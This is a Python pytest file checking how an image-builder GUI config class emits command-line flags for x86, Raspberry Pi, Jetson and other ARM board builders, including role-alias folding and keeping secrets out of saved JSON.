                       compress=False, compress_level=1).to_cli_args()
    assert "--compress-level" not in args and "--compress" not in args


def test_compress_level_out_of_range_is_clamped_not_shipped():
    """The builders hard-error on anything outside 0-9 (`--compress-level must be a
    single digit`). A --config JSON carrying junk must not be able to kill a build
    mid-run, so emission clamps to the nearest legal preset instead."""
    hi = ImageConfig(mode="cloud", role="desktop", platform="x86",
                     compress_level=42).to_cli_args()
    assert "--compress-level" not in hi              # clamps to 9 == the default
    lo = ImageConfig(mode="cloud", role="desktop", platform="x86",
                     compress_level=-5).to_cli_args()
    assert ("--compress-level", "0") in pairs(lo)
    junk = ImageConfig(mode="cloud", role="desktop", platform="x86",
                       compress_level="nine").to_cli_args()
    assert "--compress-level" not in junk
    assert tuple(COMPRESS_LEVEL_CHOICES) == tuple(range(10))


def test_flavor_media_platforms_are_exactly_the_flavor_emitting_builders():
    """FLAVOR_MEDIA_PLATFORMS drives two GUI copy claims on the Review page — the
    greyed --installer-iso row's redirect to the Flavor control, and the --compress
    caption's ISO-vs-.img split. Both are only true for the builders whose media really
    IS chosen by --flavor, so pin the tuple to real emission rather than to a list
    somebody kept in their head."""
    _ROLE = {"x86": "desktop", "rpi5": "rpi5-desktop", "frite": "frite",
             "jetson": "edge-ai", "orangepi5": "orangepi5",
             "orangepizero2": "orangepizero2", "orangepizero2w": "orangepizero2w",
             "orangepizero3": "orangepizero3", "orangepi3-lts": "orangepi3-lts",
             "orangepi4-lts": "orangepi4-lts"}
    derived = set()
    for platform, role in _ROLE.items():
        mode = "mesh" if platform == "jetson" else "cloud"
        if "--flavor" in ImageConfig(mode=mode, role=role,
                                     platform=platform).to_cli_args():
            derived.add(platform)
    assert derived == set(FLAVOR_MEDIA_PLATFORMS)


def test_x86_proxy_stack_tristate():
    """--proxy-stack is TRI-STATE like the builder (PROXY_STACK=auto is ITS default,
    resolved to on for client desktops): auto emits NOTHING so the builder keeps its
    per-role default; only an explicit on/off emits the flag pair."""
    auto = ImageConfig(proxy_stack="auto").to_cli_args()
    assert "--proxy-stack" not in auto and "--no-proxy-stack" not in auto
    on = ImageConfig(proxy_stack="on").to_cli_args()
    assert "--proxy-stack" in on and "--no-proxy-stack" not in on
    off = ImageConfig(proxy_stack="off").to_cli_args()
    assert "--no-proxy-stack" in off and "--proxy-stack" not in off


def test_x86_img_size_emitted_only_when_set():
    # 0 = "(role default)": the builder sizes the compact root per role/desktop itself
    assert "--img-size" not in ImageConfig(img_size=0).to_cli_args()
    assert ("--img-size", "4096") in pairs(ImageConfig(img_size=4096).to_cli_args())


def test_x86_iso_finish_pairs_flip():
    """The BuildPage checkboxes' non-default sides: --cached / --no-live-toram /
    --no-bundle-source each replace (not join) their default counterpart."""
    args = ImageConfig(mode="standalone", role="standalone-thick", cached=True,
                       live_toram=False, bundle_source=False).to_cli_args()
    assert "--cached" in args and "--uncached" not in args
    assert "--no-live-toram" in args and "--live-toram" not in args
    assert "--no-bundle-source" in args and "--bundle-source" not in args


@pytest.mark.parametrize("mode, role, value, expected", [
    # Default: ON for a standalone image, OFF for a cloud desktop, quiet on a mesh node
    ("standalone", "standalone-thick", "", "--bundle-source"),
    ("standalone", "laptop", "", "--bundle-source"),
    ("cloud", "laptop", "", "--no-bundle-source"),
    ("mesh", "backend", "", None),
    # an explicit choice is honoured wherever it is made, a node included (#521)
    ("standalone", "standalone-thick", False, "--no-bundle-source"),
    ("cloud", "laptop", True, "--bundle-source"),
    ("mesh", "backend", True, "--bundle-source"),
    ("mesh", "backend", False, "--no-bundle-source"),
])
def test_x86_bundle_source_tristate_emission(mode, role, value, expected):
    """#521, operator decision A: bundle_source is Default / On / Off like anubis."""
    args = ImageConfig(mode=mode, role=role, platform="x86",
                       bundle_source=value).to_cli_args()
    got = [a for a in args if a in ("--bundle-source", "--no-bundle-source")]
    assert got == ([] if expected is None else [expected])


def test_bundle_source_tristate_loads_from_json():
    """A saved config that omits the key loads as Default, and 'true'/'false' strings
    normalize to bools, the same as tailscale/sso."""
    assert ImageConfig.from_dict({}).bundle_source == ""
    assert ImageConfig.from_dict({"bundle_source": True}).bundle_source is True
    assert ImageConfig.from_dict({"bundle_source": False}).bundle_source is False


# ---- rpi5: server node roles (be/fe spelled out) -----------------------------

@pytest.mark.parametrize("role,builder_role",
                         [("pki", "pki"), ("backend", "backend"), ("frontend", "frontend"),
                          ("rpi5-desktop", "desktop")])
def test_rpi5_roles_golden(role, builder_role):
    args = ImageConfig(mode="mesh", role=role, platform="rpi5", tailscale=True).to_cli_args()
    # WS-SUPER-B: mesh images record the derived Tailscale root domain.
    assert args == ["--role", builder_role, "--env", "test",
                    "--superdomain", "hugmesh.internal", *ALL_TAIL]


def test_rpi5_standalone_desktop():
    # --standalone only composes onto rpi5-desktop (builder --role desktop);
    # the builder itself hard-errors on the cluster-node roles.
    args = ImageConfig(mode="mesh", role="rpi5-desktop", platform="rpi5", tailscale=True,
                       standalone=True, local_user="alice", local_pass="s3cret",
                       encrypt_root=True, luks_pass="hunter2").to_cli_args()
    assert args == ["--role", "desktop", "--env", "test",
                    "--superdomain", "hugmesh.internal",
                    "--standalone", "--local-user", "alice", "--local-pass", "s3cret",
                    *ALL_TAIL, "--encrypt-root", "--luks-pass", "hunter2"]


def test_rpi5_full_surface():
    cfg = ImageConfig(mode="mesh", role="frontend", platform="rpi5", tailscale=False,
                      brand="acme", brand_title="Acme", org="Acme-Org",
                      cluster_domain="acme.example", enable_wifi=True, enable_bluetooth=True,
                      root_login="prohibit-password", img_size=4096, compress=True, resume=True,
                      optional_services=["akkoma", "owncast"], enable_games=True,
                      character_studio=True)
    args = cfg.to_cli_args()
    assert args == ["--role", "frontend", "--env", "test",
                    "--brand", "acme", "--brand-title", "Acme", "--org", "Acme-Org",
                    "--cluster-domain", "acme.example",
                    "--superdomain", "acme.internal", "--skip-mesh",
                    "--enable-wifi", "--enable-bluetooth",
                    "--permit-root-login", "prohibit-password",
                    "--img-size", "4096", "--compress", "--resume",
                    "--optional-services", "akkoma owncast", "--enable-games",
                    "--with-character-studio"]


def test_rpi5_board_unset_emits_nothing():
    """board="" (the dataclass default) must NOT emit --board at all — the
    builder's own default (rpi5) applies, exactly like every existing rpi5
    golden test above (none of them pass board=...)."""
    args = ImageConfig(mode="mesh", role="pki", platform="rpi5", tailscale=True).to_cli_args()
    assert args == ["--role", "pki", "--env", "test",
                    "--superdomain", "hugmesh.internal", *ALL_TAIL]
    assert "--board" not in args


@pytest.mark.parametrize("board", ["rpi5", "rpi4", "rpi3"])
def test_rpi5_board_axis(board):
    """build-rpi5-stage4.sh --board (Phase 6 Pi 4 support, Phase 8 Pi 3 support)
    — mirrors test_jetson_board_axis: --board rides right after --role, before
    the shared --env/_arm_common_args() surface. (This is a pure CLI-arg
    composition test — ImageConfig does not pre-validate rpi3's desktop-only
    constraint; role="backend" here would hard-error at the builder, which is by
    design — see test_rpi5_board_rpi3_composes_with_desktop_standalone below
    for the actually-valid rpi3 shape.)"""
    args = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                       board=board).to_cli_args()
    assert args == ["--role", "backend", "--board", board, "--env", "test",
                    "--superdomain", "hugmesh.internal", *ALL_TAIL]


def test_rpi5_board_composes_with_desktop_standalone():
    """--board rpi4 must compose cleanly with the desktop role's --standalone/
    LUKS2 surface (Phase 6 reuses ALL of the Phase 2b/Phase 3 machinery)."""
    args = ImageConfig(mode="mesh", role="rpi5-desktop", platform="rpi5", tailscale=True,
                       board="rpi4", standalone=True, local_user="alice",
                       encrypt_root=True).to_cli_args()
    assert args == ["--role", "desktop", "--board", "rpi4", "--env", "test",
                    "--superdomain", "hugmesh.internal",
                    "--standalone", "--local-user", "alice", *ALL_TAIL, "--encrypt-root"]


def test_rpi5_board_rpi3_composes_with_desktop_standalone():
    """--board rpi3 (Phase 8, DESKTOP-ONLY — the builder hard-errors on any
    other --role) must compose cleanly with the desktop role's --standalone/
    LUKS2 surface too, same as --board rpi4 above."""
    args = ImageConfig(mode="mesh", role="rpi5-desktop", platform="rpi5", tailscale=True,
                       board="rpi3", standalone=True, local_user="alice",
                       encrypt_root=True).to_cli_args()
    assert args == ["--role", "desktop", "--board", "rpi3", "--env", "test",
                    "--superdomain", "hugmesh.internal",
                    "--standalone", "--local-user", "alice", *ALL_TAIL, "--encrypt-root"]


def test_rpi5_generic_golden():
    """The plain-Gentoo unbranded arm64 server (the rpi5 builder's default role) —
    standalone mode (no tailnet) emits --skip-mesh; role passes through unmapped."""
    args = ImageConfig(mode="standalone", role="generic", platform="rpi5").to_cli_args()
    assert args == ["--role", "generic", "--env", "test", "--skip-mesh", *ALL_TAIL]


def test_rpi5_generic_with_mesh_golden():
    args = ImageConfig(mode="standalone", role="generic", platform="rpi5",
                       tailscale=True).to_cli_args()
    assert args == ["--role", "generic", "--env", "test", *ALL_TAIL]


def test_rpi5_never_emits_x86_only_flags():
    # --encrypt-root is genuinely NOT x86-only (rpi5/frite both support it) —
    # excluded from this list; see test_rpi5_frite_encryption_flags below.
    args = ImageConfig(mode="mesh", role="pki", platform="rpi5",
                       installer_ui="all", cached=True, desktop="thin",
                       steam="native").to_cli_args()
    for flag in ("--local-user", "--installer-ui", "--cached", "--uncached", "--desktop",
                 "--steam", "--with-tailscale", "--no-tailscale",
                 "--with-sso", "--no-sso", "--person-role", "--live-toram", "--bundle-source"):
        assert flag not in args


def test_rpi5_frite_encryption_flags():
    # --encrypt-root/--luks-pass landed on rpi5 (Phase 2b) and frite (Phase 2a).
    # jetson is EXCLUDED here — see test_jetson_encrypt_root_and_standalone_blocked
    # below: build-jetson-stage4.sh hard-blocks --encrypt-root unconditionally
    # (commit 92a847b), so this platform never reaches this flag combination.
    for platform, extra in (("rpi5", {"role": "pki"}), ("frite", {})):
        args = ImageConfig(mode="mesh", platform=platform,
                           encrypt_root=True, luks_pass="sekrit", **extra).to_cli_args()
        assert "--encrypt-root" in args
        assert ("--luks-pass", "sekrit") in pairs(args)


def test_jetson_encrypt_root_and_standalone_blocked():
    # build-jetson-stage4.sh hard-blocks --encrypt-root (and --standalone, which
    # forces it on) unconditionally: the Orin's single boot+root partition means
    # LUKS2-encrypting it leaves the UEFI firmware unable to find a kernel — see
    # docs/STANDALONE-DESKTOP.md's Jetson section. config.py must refuse to emit
    # this combination too (a real, permanent boot-chain limitation, not a
    # deferred gap this test should silently outlive).
    with pytest.raises(ValueError, match="jetson"):
        ImageConfig(mode="mesh", platform="jetson", encrypt_root=True, luks_pass="sekrit").to_cli_args()
    with pytest.raises(ValueError, match="jetson"):
        ImageConfig(mode="mesh", platform="jetson", role="desktop",
                    standalone=True, local_user="alice").to_cli_args()
    # bare jetson (no encrypt_root/standalone at all) is unaffected
    args = ImageConfig(mode="mesh", platform="jetson", role="edge-ai").to_cli_args()
    assert "--encrypt-root" not in args
    assert "--standalone" not in args


# ---- frite: arm64 client (board x flavor x desktop, no --role) ----------------

def test_frite_defaults_golden():
    # cloud mode + never-set tailscale ("" tri-state) resolves the mesh ON — the
    # mode default the GUI seeds — so NO --skip-mesh (a defaults-only cloud config
    # used to print a mesh-less client: the PR #304 verify-pass defect).
    args = ImageConfig(mode="cloud", role="frite", platform="frite").to_cli_args()
    assert args == ["--board", "la-frite", "--flavor", "both", "--env", "test", *ALL_TAIL]


@pytest.mark.parametrize("board", ["la-frite", "le-potato", "sweet-potato"])
@pytest.mark.parametrize("flavor", ["live", "installer", "both"])
@pytest.mark.parametrize("desktop", ["light", "none"])
def test_frite_board_flavor_desktop_matrix(board, flavor, desktop):
    args = ImageConfig(mode="cloud", role="frite", platform="frite", tailscale=True,
                       board=board, flavor=flavor, desktop=desktop).to_cli_args()
    assert args == ["--board", board, "--flavor", flavor, "--desktop", desktop,
                    "--env", "test", *ALL_TAIL]
    assert "--role" not in args


# ---- every OLD spelling still reaches the right builder token -----------------
# The contract is: aliases are accepted on INPUT forever, and NEVER appear on OUTPUT.
# These two tests are the Studio-side half of that (tests/scripts/test-role-key-
# spelling.sh is the shell-side half). They exist because a half-done rename is the
# dangerous state: 251 saved session records on a working machine hold the old ids,
# and every `.get(role, default)` in the Studio answers an unrecognised id with a
# silent default rather than an error.

@pytest.mark.parametrize("old,canonical", [
    ("be", "backend"), ("fe", "frontend"), ("be+gpu", "backend-gpu"),
    ("host", "backend-gpu"), ("edge_ai", "edge-ai"), ("edge-ai", "edge-ai"),
    ("standalone-full", "standalone-thick"),
])
def test_an_old_x86_role_id_still_emits_the_canonical_token(old, canonical):
    """A config restored from an older session (or hand-written by an operator who
    learned the old short `be` spelling) must build the SAME image, and must EMIT the canonical
    spelling — the builder never sees two names for one role."""
    cfg = ImageConfig.from_dict({"mode": "mesh", "role": old, "platform": "x86",
                                 "tailscale": True})
    assert cfg.to_cli_args()[:2] == ["--role", canonical]


@pytest.mark.parametrize("old,canonical", [
    ("be", "backend"), ("fe", "frontend"), ("full", "omnibus"),
    ("gpu-host", "backend-gpu"), ("gpu_host", "backend-gpu"), ("edge_ai", "edge-ai"),
])
def test_an_old_arm_role_id_still_emits_the_canonical_token(old, canonical):
    plat = "rpi5" if canonical in ("backend", "frontend") else "jetson"
    cfg = ImageConfig.from_dict({"mode": "mesh", "role": old, "platform": plat,
                                 "tailscale": True})
    assert cfg.to_cli_args()[:2] == ["--role", canonical]


def test_the_composite_ids_are_NOT_folded_on_load():
    """rpi5-desktop / jetson-desktop carry a PLATFORM, not just a spelling. Folding
    them at load would drop that half and silently target the wrong builder; they are
    resolved only by the per-platform argv emitters, which have already spent it."""
    cfg = ImageConfig.from_dict({"mode": "mesh", "role": "rpi5-desktop", "platform": "rpi5"})
    assert cfg.role == "rpi5-desktop"
    assert cfg.to_cli_args()[:2] == ["--role", "desktop"]


# ---- jetson: EXPERIMENTAL arm64 Tegra node (frite conventions + --role) -------

@pytest.mark.parametrize("role,builder_role",
                         [("edge-ai", "edge-ai"), ("omnibus", "omnibus"),
                          ("backend-gpu", "backend-gpu"), ("jetson-desktop", "desktop")])
def test_jetson_roles_golden(role, builder_role):
    args = ImageConfig(mode="mesh", role=role, platform="jetson", tailscale=True).to_cli_args()
    assert args == ["--role", builder_role, "--env", "test",
                    "--superdomain", "hugmesh.internal", *ALL_TAIL]


def test_jetson_shared_arm_surface():
    args = ImageConfig(mode="mesh", role="edge-ai", platform="jetson", tailscale=False,
                       brand="acme", enable_wifi=True, img_size=8192,
                       compress=True, resume=True).to_cli_args()
    assert args == ["--role", "edge-ai", "--env", "test", "--brand", "acme",
                    "--superdomain", "acme.internal",
                    "--skip-mesh", "--enable-wifi", "--img-size", "8192",
                    "--compress", "--resume"]


@pytest.mark.parametrize("board", ["orin-nano", "orin-nano-4gb",
                                   "orin-nx-8gb", "orin-nx-16gb"])
def test_jetson_board_axis(board):
    args = ImageConfig(mode="mesh", role="edge-ai", platform="jetson", tailscale=True,
                       board=board).to_cli_args()
    assert args == ["--role", "edge-ai", "--board", board, "--env", "test",
                    "--superdomain", "hugmesh.internal", *ALL_TAIL]


# ---- env threading (test|prod baked per channel) ------------------------------

@pytest.mark.parametrize("platform,role", [("x86", "omnibus"), ("rpi5", "pki"),
                                           ("frite", "frite"), ("jetson", "edge-ai")])
@pytest.mark.parametrize("env", ["test", "prod"])
def test_env_threads_through_every_platform(platform, role, env):
    args = ImageConfig(mode="mesh" if platform != "frite" else "cloud",
                       role=role, platform=platform, env=env).to_cli_args()
    assert ("--env", env) in pairs(args)


@pytest.mark.parametrize("env", ENV_CHOICES)
def test_env_threads_through_the_plain_gentoo_roles(env):
    """ENV_CHOICES backs the BuildPage env picker — both values must translate for
    the new plain-Gentoo arms exactly like every other role."""
    ua = ImageConfig(mode="standalone", role="standalone-unaffiliated", platform="x86",
                     env=env, bundle_source=False).to_cli_args()
    assert ("--env", env) in pairs(ua)
    gen = ImageConfig(mode="standalone", role="generic", platform="rpi5",
                      env=env).to_cli_args()
    assert ("--env", env) in pairs(gen)


# ---- GPU driver matrix (the HardwarePage combo mirrors the builder) ------------

def test_gpu_driver_choices_cover_the_builder_matrix():
    # build-x86-host-stage4.sh: --gpu-driver must be: all-free | nvidia-free |
    # nvidia | amd-free | amd-pro | intel-free | intel-pro | none ("auto" = the
    # Studio's don't-emit value, resolved by the builder per role).
    assert GPU_DRIVER_CHOICES == ("auto", "all-free", "nvidia-free", "nvidia",
                                  "amd-free", "amd-pro", "intel-free", "intel-pro", "none")
    # vendor aliases normalize INTO the canonical set and never appear in the combo
    for alias, canonical in GPU_DRIVER_ALIASES.items():
        assert canonical in GPU_DRIVER_CHOICES
        assert alias not in GPU_DRIVER_CHOICES


@pytest.mark.parametrize("driver", [d for d in GPU_DRIVER_CHOICES if d != "auto"])
def test_gpu_driver_matrix_emits_verbatim(driver):
    args = ImageConfig(mode="standalone", role="standalone-thick",
                       gpu_driver=driver).to_cli_args()
    assert ("--gpu-driver", driver) in pairs(args)


def test_gpu_driver_auto_emits_nothing():
    assert "--gpu-driver" not in ImageConfig(gpu_driver="auto").to_cli_args()


# ---- secrets: live command only, never persisted -------------------------------

def test_local_pass_reaches_command_but_never_json(tmp_path):
    cfg = ImageConfig(mode="standalone", role="standalone-thick",
                      local_pass="hunter2", luks_pass="tr0ub4dor")
    args = cfg.to_cli_args()
    assert ("--local-pass", "hunter2") in pairs(args)
    assert ("--luks-pass", "tr0ub4dor") in pairs(args)
    path = tmp_path / "cfg.json"
    warnings = cfg.save(str(path))
    assert len(warnings) == 2  # both secrets were set -> both flagged as not saved
    raw = json.loads(path.read_text(encoding="utf-8"))
    assert raw["local_pass"] == "" and raw["luks_pass"] == ""
    assert "hunter2" not in path.read_text(encoding="utf-8")
    reloaded = ImageConfig.load(str(path))
    assert reloaded.local_pass == "" and reloaded.luks_pass == ""
    assert "--local-pass" not in reloaded.to_cli_args()


def test_save_without_secrets_warns_nothing(tmp_path):
    path = tmp_path / "cfg.json"
    assert ImageConfig().save(str(path)) == []


def test_to_dict_secret_optin():
    cfg = ImageConfig(local_pass="x")
    assert cfg.to_dict()["local_pass"] == ""
    assert cfg.to_dict(include_secrets=True)["local_pass"] == "x"


# ---- extra-flags escape hatch ---------------------------------------------------

def test_extra_flags_shlex_split_appended_last():
    cfg = ImageConfig(mode="mesh", role="pki", platform="rpi5", tailscale=True,
                      extra_flags='--grow none --seed-url "http://mirror/x y"')
    args = cfg.to_cli_args()
    assert args[-4:] == ["--grow", "none", "--seed-url", "http://mirror/x y"]


def test_extra_flags_bad_quoting_raises():
    with pytest.raises(ValueError):
        ImageConfig(extra_flags='--foo "unclosed').to_cli_args()


# ---- round-trip / forward-compat -------------------------------------------------

def test_new_fields_round_trip(tmp_path):
    cfg = ImageConfig(mode="cloud", role="frite", platform="frite", board="le-potato",
                      flavor="live", desktop="light", steam="none",
                      optional_services=["tube"], enable_games=True,
                      encrypt_root=True, unlock_keyfile="login", unlock_yubikey="boot",
                      compress=True, resume=True, extra_flags="--skip-uboot")
    p = tmp_path / "c.json"
    cfg.save(str(p))
    r = ImageConfig.load(str(p))
    assert (r.platform, r.board, r.flavor, r.desktop) == ("frite", "le-potato", "live", "light")
    assert r.optional_services == ["tube"] and r.enable_games and r.encrypt_root
    assert (r.unlock_keyfile, r.unlock_yubikey) == ("login", "boot")
    assert r.compress and r.resume and r.extra_flags == "--skip-uboot"


def test_old_configs_without_platform_default_to_x86(tmp_path):
    p = tmp_path / "old.json"
    p.write_text(json.dumps({"mode": "standalone", "role": "standalone-thin"}), encoding="utf-8")
    cfg = ImageConfig.load(str(p))
    assert cfg.platform == "x86"
    assert cfg.builder_script == "build-x86-host-stage4.sh"


# ═══════════════════════════════════════════════════════════════════════════════
# WS1 gap coverage: new fields, per-platform emission, secret masking, and the
# machine-checked PLATFORM_FIELD_SUPPORT capability table (WS2/WS6 consume it).
# ═══════════════════════════════════════════════════════════════════════════════

# ---- G17: role-catalog reachability holes closed --------------------------------

def test_g17_rpi5_reachable_in_cloud_mode():
    flat = {(r, p) for r, plats, _ in ROLE_CHOICES["cloud"] for p in plats}
    assert ("rpi5-desktop", "rpi5") in flat


@pytest.mark.parametrize("role,plat", [("frite", "frite"), ("orangepi5", "orangepi5"),
                                       ("orangepizero2", "orangepizero2"),
                                       ("orangepizero2w", "orangepizero2w"),
                                       ("orangepizero3", "orangepizero3"),
                                       ("orangepi3-lts", "orangepi3-lts")])
def test_g17_arm_clients_reachable_in_standalone_mode(role, plat):
    flat = {(r, p) for r, plats, _ in ROLE_CHOICES["standalone"] for p in plats}
    assert (role, plat) in flat
    # and a standalone ARM build actually threads --standalone + FDE
    args = ImageConfig(mode="standalone", role=role, platform=plat, standalone=True,
                       local_user="alice", encrypt_root=True).to_cli_args()
    assert "--standalone" in args and "--encrypt-root" in args
    assert ("--local-user", "alice") in pairs(args)


# ---- G1: --cluster-domain is emitted (was a dead field on x86) -------------------

def test_g1_cluster_domain_emitted_for_x86_cloud_client():
    args = ImageConfig(mode="cloud", role="desktop", platform="x86", tailscale=True, sso=True,
                       cluster_domain="acme.example").to_cli_args()
    assert ("--cluster-domain", "acme.example") in pairs(args)


def test_g1_cluster_domain_emitted_for_x86_mesh_node():
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True, sso=True,
                       cluster_domain="acme.example").to_cli_args()
    assert ("--cluster-domain", "acme.example") in pairs(args)


def test_g1_cluster_domain_default_and_standalone_suppress():
    # default value is never emitted, and standalone (no cluster plane) never emits it
    assert "--cluster-domain" not in ImageConfig(mode="cloud", role="desktop",
                                                 platform="x86").to_cli_args()
    assert "--cluster-domain" not in ImageConfig(mode="standalone", role="standalone-thick",
                                                 platform="x86",
                                                 cluster_domain="acme.example").to_cli_args()


# ---- the cluster-identity SURFACE predicate (NetworkPage's "Identity & domain") ----

def test_cluster_identity_applies_is_platform_asymmetric():
    """cluster_identity_applies() must be a function of (platform, mode), NOT mode alone.

    Operator report 2026-08-26: "There should also be no inbetween menu for configuring
    domain" on the standalone flow (their image: role=standalone-unaffiliated /
    platform=x86, session 20260826-151356-64070a). The obvious fix — key the gate on
    `mode in ("cloud","mesh")` — would be WRONG on ARM and would silently drop a flag the
    builders take:

      * x86:  _x86_args:3582 wraps --cluster-domain/--games-domain/--release-state in
              `if self.mode in ("cloud","mesh")`, so on a standalone x86 image the group
              asks a question with no emitted answer -> hide it.
      * rpi5: _arm_common_args:3156-3157 emits --cluster-domain in EVERY mode (shared by
              all nine ARM builder methods) and build-rpi5-stage4.sh:3386 bakes
              ${CLUSTER_DOMAIN} into /etc/hugmesh/cluster-domain with no mode or role
              fork at all -> a standalone rpi5 image REALLY carries a cluster domain.

    The three asserts below are exactly those two builders' truth plus the control case.
    Each is cross-checked against the ARGV so the predicate cannot drift away from what
    to_cli_args() actually emits — which is the only property a hide-gate may key on
    (hiding is paired with a clear that leaves the output unchanged)."""
    x86_standalone = ImageConfig(mode="standalone", role="standalone-thick", platform="x86",
                                 cluster_domain="acme.example")
    rpi5_standalone = ImageConfig(mode="standalone", role="generic", platform="rpi5",
                                  cluster_domain="acme.example")
    x86_cloud = ImageConfig(mode="cloud", role="desktop", platform="x86", tailscale=True,
                            sso=True, cluster_domain="acme.example")

    assert cluster_identity_applies(x86_standalone) is False
    assert cluster_identity_applies(rpi5_standalone) is True
    assert cluster_identity_applies(x86_cloud) is True

    # ...and the predicate agrees with emission in all three cells.
    assert "--cluster-domain" not in x86_standalone.to_cli_args()
    assert ("--cluster-domain", "acme.example") in pairs(rpi5_standalone.to_cli_args())
    assert ("--cluster-domain", "acme.example") in pairs(x86_cloud.to_cli_args())


def test_cluster_identity_applies_reads_only_platform_and_mode():
    """MUTATION-STYLE GUARD: the role must NOT move the answer. --cluster-domain is baked
    for cluster NODES and CLIENTS alike (_x86_args emits it outside the
    `role not in X86_NODE_ROLES` gate that --person-role/--domains sit behind), so a class
    axis here would be an invented constraint — the exact failure mode FieldScope's
    docstring records for the --standalone class rule."""
    for role in ("desktop", "laptop", "omnibus", "pki", "backend", "frontend"):
        mode = "mesh" if role in X86_NODE_ROLES else "cloud"
        assert cluster_identity_applies(
            ImageConfig(mode=mode, role=role, platform="x86", tailscale=True, sso=True))
    for role in ("standalone-thin", "standalone-thick", UNAFFILIATED_ROLE):
        assert not cluster_identity_applies(
            ImageConfig(mode="standalone", role=role, platform="x86", bundle_source=False))


def test_cluster_identity_applies_stays_true_where_only_cluster_domain_is_parsed():
    """`any`, not `all`. On frite/jetson/orangepi* --games-domain and --release-state are
    not parsed at all (PLATFORM_FIELD_SUPPORT: x86+rpi5), but --cluster-domain IS baked in
    every mode — so the surface must still be offered there, and NetworkPage's separate
    per-field platform gate (gate_widgets) is what greys the two rows that do not apply."""
    for plat, role in (("frite", "frite"), ("jetson", "jetson-desktop"),
                       ("orangepi5", "orangepi5")):
        cfg = ImageConfig(mode="standalone", role=role, platform=plat,
                          cluster_domain="acme.example")
        assert cluster_identity_applies(cfg), f"{plat} bakes a cluster domain in standalone"
        # x86 + rpi5, and the Orange Pi node boards (whose builders parse it for a NODE
        # role only — FIELD_SCOPE carries that class rule; the orangepi5 DESKTOP above
        # still does not take it).
        assert set(PLATFORM_FIELD_SUPPORT["games_domain"]) == {
            "x86", "rpi5", "orangepi5", "orangepi4-lts"}
        if plat == "orangepi5":
            assert not field_in_scope("games_domain", cfg)


# ---- G18: explicit --person-role picker; node roles carry none ------------------

def test_g18_explicit_person_role_overrides_derivation():
    args = ImageConfig(mode="cloud", role="laptop", platform="x86", tailscale=True, sso=True,
                       person_role="admin").to_cli_args()
    assert ("--person-role", "admin") in pairs(args)


def test_g18_person_role_derives_from_users_in_cloud():
    args = ImageConfig(mode="cloud", role="desktop", platform="x86", tailscale=True, sso=True,
                       users=[User(username="jo", role="mod")]).to_cli_args()
    assert ("--person-role", "mod") in pairs(args)


def test_g18_client_role_still_emits_domains():
    args = ImageConfig(mode="cloud", role="desktop", platform="x86", tailscale=True, sso=True,
                       domains=[Domain(name="a.example"), Domain(name="b.example")]).to_cli_args()
    assert ("--domains", "a.example,b.example") in pairs(args)
    assert ("--person-role", "user") in pairs(args)


# ---- G3/G4/G6: brand profile / release-state / games-domain ---------------------

def test_g3_brand_profile_emits_config_on_every_platform():
    for plat, extra in (("x86", dict(role="desktop", mode="cloud")),
                        ("rpi5", dict(role="backend", mode="mesh")),
                        ("frite", dict(role="frite", mode="cloud"))):
        args = ImageConfig(platform=plat, brand_profile="/tmp/brand.conf", **extra).to_cli_args()
        assert ("--config", "/tmp/brand.conf") in pairs(args)


def test_g4_release_state_x86_and_rpi5_only():
    x = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                    release_state="public").to_cli_args()
    assert ("--release-state", "public") in pairs(x)
    r = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                    release_state="internal").to_cli_args()
    assert ("--release-state", "internal") in pairs(r)
    # frite does not parse it -> never emitted
    f = ImageConfig(mode="cloud", role="frite", platform="frite",
                    release_state="public").to_cli_args()
    assert "--release-state" not in f


def test_g6_games_domain_x86_and_rpi5():
    x = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                    games_domain="games.acme.example").to_cli_args()
    assert ("--games-domain", "games.acme.example") in pairs(x)
    r = ImageConfig(mode="mesh", role="frontend", platform="rpi5", tailscale=True,
                    games_domain="games.acme.example").to_cli_args()
    assert ("--games-domain", "games.acme.example") in pairs(r)


# ---- G5: Secure Boot family (x86) -----------------------------------------------

def test_g5_secure_boot_tristate_and_keys():
    off = ImageConfig(mode="standalone", role="standalone-thick", secure_boot="off").to_cli_args()
    assert "--no-secure-boot" in off and "--secure-boot" not in off
    on = ImageConfig(mode="standalone", role="standalone-thick", secure_boot="on").to_cli_args()
    assert "--secure-boot" in on and "--no-secure-boot" not in on
    blank = ImageConfig(mode="standalone", role="standalone-thick").to_cli_args()
    assert "--secure-boot" not in blank and "--no-secure-boot" not in blank
    keys = ImageConfig(mode="standalone", role="standalone-thick", keys_usb="/mnt/keys",
                       secureboot_key="/k.pem", secureboot_cert="/c.pem").to_cli_args()
    p = pairs(keys)
    assert ("--keys-usb", "/mnt/keys") in p
    assert ("--secureboot-key", "/k.pem") in p and ("--secureboot-cert", "/c.pem") in p


def test_g5_secure_boot_never_on_arm():
    args = ImageConfig(mode="mesh", role="backend", platform="rpi5", tailscale=True,
                       secure_boot="on", keys_usb="/mnt/keys").to_cli_args()
    for flag in ("--secure-boot", "--no-secure-boot", "--keys-usb"):
        assert flag not in args


# ---- G13/G14: none / all / exclude services semantics ---------------------------

def test_g13_explicit_none_services():
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                       optional_services=[SERVICES_NONE]).to_cli_args()
    # EXPLICIT none: --optional-services "" (an empty argv element), not "no flag"
    i = args.index("--optional-services")
    assert args[i + 1] == ""


def test_g14_all_services_sentinel():
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                       optional_services=[SERVICES_ALL]).to_cli_args()
    assert "--all-services" in args
    assert "--optional-services" not in args


def test_g14_exclude_services_subtractive():
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True,
                       optional_services=["akkoma", "tuwunel"],
                       exclude_services=["tuwunel"]).to_cli_args()
    assert ("--optional-services", "akkoma tuwunel") in pairs(args)
    assert ("--exclude-services", "tuwunel") in pairs(args)


def test_g13_empty_list_leaves_builder_default():
    args = ImageConfig(mode="mesh", role="omnibus", platform="x86", tailscale=True).to_cli_args()
    assert "--optional-services" not in args and "--all-services" not in args


# ---- G15: infra service slugs reachable on rpi5 (no dedicated flag there) --------

def test_g15_rpi5_infra_slugs_in_catalog():
    assert set(INFRA_SERVICES_CHOICES) <= set(OPTIONAL_SERVICES_BY_PLATFORM["rpi5"])
